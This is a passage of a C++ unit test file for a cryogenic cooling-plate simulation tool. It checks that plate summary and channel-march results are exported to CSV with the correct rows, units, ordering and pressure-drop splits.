    two.Tf = {273.15, 274.15, 275.15};
    two.qpp = {1.0e4, 2.0e4, 3.0e4};
    cryo::ChannelResult sc;
    sc.id = 1;
    sc.length = 0.04;
    sc.mdot = 0.001;
    sc.dP = 9000.0;
    sc.hMean = 5000.0;
    sc.charge = 0.0002;
    sc.phase = cryo::ChannelPhase::Supercritical;
    sc.s = {0.0, 0.01, 0.02, 0.03, 0.04};
    sc.h = {1, 2, 3, 4, 5};
    sc.x = {0.0, 0.0, 0.0, 0.0, 0.0};  // never written: the channel is sensible
    sc.P = {8.0e5, 8.0e5, 8.0e5, 8.0e5, 8.0e5};
    sc.Tf = {300.0, 301.0, 302.0, 303.0, 313.15};
    sc.qpp = {1.0e4, 1.0e4, 1.0e4, 1.0e4};  // one bin short: the last cell is empty
    ch.channels = {two, sc};
    plate.channels = ch;
    plate.solveForResult.reset();

    // The helper: per channel, falling back to the result level.
    check(!cryostudio::ui::isSensibleChannel(two, ch), "helper: a channel with no phase is not sensible");
    check(cryostudio::ui::isSensibleChannel(sc, ch), "helper: a supercritical channel is sensible");
    cryo::PlateChannelsResult sp = ch;
    sp.phase = cryo::ChannelPhase::SinglePhase;
    check(cryostudio::ui::isSensibleChannel(sp.channels[0], sp),
          "helper: a channel with no phase falls back to the result's phase");
    check(!cryostudio::ui::isSensiblePhase(cryo::ChannelPhase::TwoPhase) &&
              !cryostudio::ui::isSensiblePhase(std::nullopt) &&
              cryostudio::ui::isSensiblePhase(cryo::ChannelPhase::SinglePhase),
          "helper: TwoPhase and absent are not sensible");

    const std::string summary = cryostudio::plateSummaryCsv(plate, stamp);
    const std::vector<std::string> rows = body(summary);
    check(findRow(rows, "channels,converged,") == "channels,converged,true,,", "channels: converged");
    check(findRow(rows, "channels,total_dP,") == "channels,total_dP,12,kPa,", "channels: total_dP kPa");
    check(findRow(rows, "channels,duty,") == "channels,duty,180,W,", "channels: duty");
    check(findRow(rows, "channels,mixed_exit_superheat,") == "channels,mixed_exit_superheat,3.5,K,",
          "channels: two-phase result-level mixed exit is a superheat");
    check(!hasRow(rows, "channels,mixed_exit_T,"), "channels: no mixed_exit_T when not sensible");
    check(findRow(rows, "channels,outer_iterations,") == "channels,outer_iterations,7,,", "channels: iterations");
    check(findRow(rows, "channel0,exit_quality,") == "channel0,exit_quality,0.59999999999999998,,",
          "channel0: exit_quality: " + findRow(rows, "channel0,exit_quality,"));
    check(findRow(rows, "channel0,exit_superheat,") == "channel0,exit_superheat,0,K,", "channel0: exit_superheat");
    check(!hasRow(rows, "channel0,exit_T,"), "channel0: no exit_T on a two-phase channel");
    check(findRow(rows, "channel0,mdot,") == "channel0,mdot,2,g/s,", "channel0: mdot in g/s");
    check(findRow(rows, "channel0,dP,") == "channel0,dP,12,kPa,", "channel0: dP in kPa");
    check(findRow(rows, "channel0,dryout,") == "channel0,dryout,true,,", "channel0: dryout");
    check(findRow(rows, "channel0,dryout_margin,") == "channel0,dryout_margin,-1.5,K,", "channel0: margin");
    check(findRow(rows, "channel0,length,") == "channel0,length,50,mm,", "channel0: length in mm");
    check(findRow(rows, "channel1,exit_T,") == "channel1,exit_T,40,C,",
          "channel1: sensible exit is the last Tf in C: " + findRow(rows, "channel1,exit_T,"));
    check(!hasRow(rows, "channel1,exit_quality,") && !hasRow(rows, "channel1,exit_superheat,"),
          "channel1: no quality or superheat on a sensible channel");
    // Order: plate, channels, channel<id>, (solve_for), warning.
    std::size_t iPlate = 0, iCh = 0, iC0 = 0, iC1 = 0, iWarn = 0;
    for (std::size_t i = 0; i < rows.size(); ++i) {
      if (rows[i].rfind("plate,iterations,", 0) == 0) iPlate = i;
      if (rows[i].rfind("channels,converged,", 0) == 0) iCh = i;
      if (rows[i].rfind("channel0,mdot,", 0) == 0) iC0 = i;
      if (rows[i].rfind("channel1,mdot,", 0) == 0) iC1 = i;
      if (rows[i].rfind("warning,", 0) == 0) iWarn = i;
    }
    check(iPlate < iCh && iCh < iC0 && iC0 < iC1 && iC1 < iWarn, "channels: row order");

    // A sensible result-level mixed exit T, in C.
    cryo::PlateSimResult sens = plate;
    sens.channels->phase = cryo::ChannelPhase::SinglePhase;
    sens.channels->mixedExitTemperature = 310.15;
    const std::vector<std::string> sRows = body(cryostudio::plateSummaryCsv(sens, stamp));
    check(findRow(sRows, "channels,mixed_exit_T,") == "channels,mixed_exit_T,37,C,",
          "channels: sensible mixed_exit_T in C: " + findRow(sRows, "channels,mixed_exit_T,"));
    check(!hasRow(sRows, "channels,mixed_exit_superheat,"), "channels: no superheat row when sensible");
    check(findRow(sRows, "channel0,exit_T,") == "channel0,exit_T,2,C,",
          "channels: the result's phase reaches a channel with none");

    // ---- E18 2D.7, spec 2D acceptance test 6: the dP split rows of plate_summary -------------
    // The two-phase and supercritical result above carries no dPParts, so no split row.
    for (const std::string& r : rows)
      check(r.find(",dP_friction,") == std::string::npos && r.find(",dP_ports,") == std::string::npos &&
                r.find(",dP_accel,") == std::string::npos,
            "2D split: a two-phase / supercritical summary has no split row: " + r);
    {
      // A single-phase result: channels 0 and 7 carry their split (the self-golden's channel 0 and
      // 4 values, Pa); channel 3 was floored, so it carries none ([F] rulings 30(c), 37).
      cryo::PlateChannelsResult spc;
      spc.phase = cryo::ChannelPhase::SinglePhase;
      spc.converged = true;
      spc.totalDP = 63.45687802216643;
      spc.duty = 200.0;
      spc.mixedExitTemperature = 302.39233509649534;
      spc.outerIterations = 4;
      cryo::ChannelResult a;
      a.id = 0;
      a.length = 0.054;
      a.mdot = 0.0039994147973697325;
      a.dP = 63.463736448204145;
      a.phase = cryo::ChannelPhase::SinglePhase;
      a.hMean = 2277.558000694113;
      a.Tf = {300.0, 302.4};
      a.dPParts = cryo::ChannelDpParts{30.50462684442503, 29.04082300102113, 3.9182866028439145};
      cryo::ChannelResult floored = a;
      floored.id = 3;
      floored.dP = 100000.0;
      floored.dPParts.reset();
      cryo::ChannelResult b = a;
      b.id = 7;
      b.dP = 63.467735007579904;
      b.dPParts = cryo::ChannelDpParts{30.51508196873442, 29.03551656293947, 3.9171364757711333};
      spc.channels = {a, floored, b};
      cryo::PlateSimResult spr = plate;
      spr.channels = spc;
      const std::string spCsv = cryostudio::plateSummaryCsv(spr, stamp);
      check(startsWithEnvelope(spCsv, "plate_summary"),
            "2D split: the format line stays cryostudio-export-1");
      const std::vector<std::string> sp = body(spCsv);
      const auto indexOf = [&sp](const std::string& prefix) -> std::size_t {
        for (std::size_t i = 0; i < sp.size(); ++i)
          if (sp[i].rfind(prefix, 0) == 0) return i;
        return sp.size();
      };
      const auto cell = [](const std::string& row, int index) {
        std::istringstream in(row);
        std::string c;
        for (int i = 0; i <= index && std::getline(in, c, ','); ++i) {
        }
        return c;
      };
      for (const cryo::ChannelResult* c : {&a, &b}) {
        const std::string scope = "channel" + std::to_string(c->id);
        const std::size_t len = indexOf(scope + ",length,");
        check(len + 3 < sp.size(), "2D split: " + scope + " has its length row and three after it");
        if (len + 3 >= sp.size()) continue;
        const char* quantities[3] = {"dP_friction", "dP_ports", "dP_accel"};
        const double parts[3] = {c->dPParts->friction, c->dPParts->ports, c->dPParts->acceleration};
        double sumKpa = 0.0;
        for (int k = 0; k < 3; ++k) {
          const std::string& r = sp[len + 1 + static_cast<std::size_t>(k)];
          const std::string prefix = scope + "," + quantities[k] + ",";
          check(r.rfind(prefix, 0) == 0 && r.size() > 5 && r.substr(r.size() - 5) == ",kPa,",
                "2D split: " + prefix + " directly after length, in kPa: " + r);
          const double v = std::strtod(cell(r, 2).c_str(), nullptr);
          check(v == parts[k] / 1e3, "2D split: " + prefix + " is the stored part in kPa: " + r);
          sumKpa += v;
        }
        const double dpKpa = std::strtod(cell(findRow(sp, scope + ",dP,"), 2).c_str(), nullptr);
        check(std::abs(sumKpa - dpKpa) <= 1e-4,
              "2D split: " + scope + " parts sum to its dP row within 0.1 Pa");
      }
      // The floored channel: no split, its length row followed by the next channel's first row.
      check(!hasRow(sp, "channel3,dP_friction,") && !hasRow(sp, "channel3,dP_ports,") &&
                !hasRow(sp, "channel3,dP_accel,"),
            "2D split: a channel without dPParts has no split rows");
      check(indexOf("channel3,length,") + 1 == indexOf("channel7,mdot,"),
            "2D split: the floored channel's length row is followed by the next channel");
      // Earlier rows unchanged: dropping the split rows gives the summary of the same result with
      // no dPParts anywhere, byte for byte.
      cryo::PlateSimResult noSplit = spr;
      for (cryo::ChannelResult& c : noSplit.channels->channels) c.dPParts.reset();
      std::string withoutRows;
      for (const std::string& l : lines(spCsv))
        if (l.find(",dP_friction,") == std::string::npos && l.find(",dP_ports,") == std::string::npos &&
            l.find(",dP_accel,") == std::string::npos)
          withoutRows += l + "\n";
      check(withoutRows == cryostudio::plateSummaryCsv(noSplit, stamp),
            "2D split: the rows are additive; every other row is unchanged");
      check(body(spCsv).size() == body(cryostudio::plateSummaryCsv(noSplit, stamp)).size() + 6,
            "2D split: exactly 3 rows for each of the 2 channels that carry dPParts");
    }

    // plate_channel_march
    const std::string march = cryostudio::plateChannelMarchCsv(plate, stamp);
    check(startsWithEnvelope(march, "plate_channel_march"), "march: envelope");
    const std::vector<std::string> m = body(march);
    check(at(m, 0) == "channel_id,bin,s_mm,T_fluid_C,P_bar,quality,h_W_per_m2K,q_wall_W_per_cm2",
          "march: header equals the doc");
    check(m.size() == 1 + 8, "march: 8 data rows (3 + 5 bins)");
    int filled = 0;
    for (std::size_t i = 1; i < m.size(); ++i) {
      std::vector<std::string> cells;
      std::istringstream in(m[i]);
      std::string cell;
      while (std::getline(in, cell, ',')) cells.push_back(cell);
      if (!m[i].empty() && m[i].back() == ',') cells.push_back("");
      check(cells.size() == 8, "march: 8 cells in " + m[i]);
      if (cells.size() != 8) continue;
      const bool twoPhaseRow = cells[0] == "0";
      check(cells[5].empty() == !twoPhaseRow, "march: quality filled on two-phase rows only: " + m[i]);
      if (!cells[5].empty()) ++filled;
    }
    check(filled == 3, "march: quality on exactly the 3 two-phase rows");
    check(at(m, 1) == "0,0,0,0,3,0.10000000000000001,1000,1", "march: first row: " + at(m, 1));
    check(at(m, 3) == "0,2,20,2,2.7999999999999998,0.29999999999999999,3000,3", "march: third row: " + at(m, 3));
    check(at(m, 4) == "1,0,0,26.850000000000023,8,,1,1", "march: sensible row, empty quality: " + at(m, 4));
    check(at(m, 8) == "1,4,40,40,8,,5,", "march: a short vector gives an empty field: " + at(m, 8));
    const std::string noBom = cryostudio::plateChannelMarchCsv(plate, stamp, false);
    check(!noBom.empty() && noBom[0] == '#', "march: bom=false starts with '#'");
    cryo::PlateSimResult none = plate;
    none.channels.reset();
    check(body(cryostudio::plateChannelMarchCsv(none, stamp)).size() == 1, "march: no channels, header only");
  }

  viewModelChecks();
  fingerprintRuleChecks();
  imageModelChecks();

  if (failures != 0) {
    std::fprintf(stderr, "export_tables_test: %d failure(s)\n", failures);
    return 1;
  }
  std::puts("export_tables_test: ok");
  return 0;
}
